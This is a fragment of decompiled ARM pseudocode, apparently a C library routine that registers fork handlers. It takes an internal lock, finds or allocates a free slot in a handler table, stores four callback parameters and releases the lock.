  iVar9 = DAT_0001d108 + 0x1cfa4;
  piVar7 = (int *)(iVar9 + DAT_0001d10c);
  uVar1 = 1;
  piVar2 = piVar7;
  do {
    iVar5 = *piVar2;
    bVar12 = true;
    if (iVar5 != 0) goto LAB_0001cfe8;
    (*(code *)&SUB_ffff0fc0)(0,uVar1);
    uVar1 = extraout_r1;
    piVar2 = extraout_r2;
  } while (!bVar12);
  iVar5 = 0;
LAB_0001cfe8:
  if (iVar5 != 0) {
    __lll_lock_wait_private(piVar7);
  }
  puVar10 = (undefined4 *)(iVar9 + DAT_0001d110);
  do {
    for (uVar3 = 0; uVar3 < 0x30; uVar3 = uVar3 + 1) {
      if (puVar10[uVar3 * 7 + 6] == 0) goto LAB_0001d060;
    }
    puVar10 = (undefined4 *)*puVar10;
  } while (puVar10 != (undefined4 *)0x0);
  puVar10 = (undefined4 *)calloc(1,DAT_0001d114);
  iVar5 = DAT_0001d110;
  if (puVar10 == (undefined4 *)0x0) {
    puVar8 = (undefined4 *)0x0;
  }
  else {
    *puVar10 = *(undefined4 *)(iVar9 + DAT_0001d110);
    *(undefined4 **)(iVar9 + iVar5) = puVar10;
    uVar3 = 0x2f;
LAB_0001d060:
    puVar10[uVar3 * 7 + 6] = 1;
    puVar8 = puVar10 + uVar3 * 7 + 1;
    puVar10[uVar3 * 7 + 7] = 0;
    if (puVar8 != (undefined4 *)0x0) {
      puVar10[uVar3 * 7 + 2] = param_1;
      puVar10[uVar3 * 7 + 3] = param_2;
      puVar10[uVar3 * 7 + 4] = param_3;
      puVar10[uVar3 * 7 + 5] = param_4;
      __linkin_atfork(puVar8);
    }
  }
  iVar5 = DAT_0001d10c;
  puVar11 = (uint *)(iVar9 + DAT_0001d10c);
  do {
    uVar3 = *(uint *)(iVar9 + iVar5);
    uVar1 = 0;
    puVar4 = puVar11;
    do {
      uVar6 = *puVar4;
      bVar12 = uVar3 <= uVar6;
      if (uVar6 != uVar3) break;
      (*(code *)&SUB_ffff0fc0)(uVar3,uVar1);
      uVar1 = extraout_r1_00;
      puVar4 = extraout_r2_00;
      uVar6 = uVar3;
    } while (!bVar12);
    if (uVar6 == uVar3) {
      if (1 < (int)uVar6) {
        software_interrupt(0);
      }
      if (puVar8 == (undefined4 *)0x0) {
        uVar1 = 0xc;
      }
      else {
        uVar1 = 0;
      }
      return uVar1;
    }
  } while( true );
}
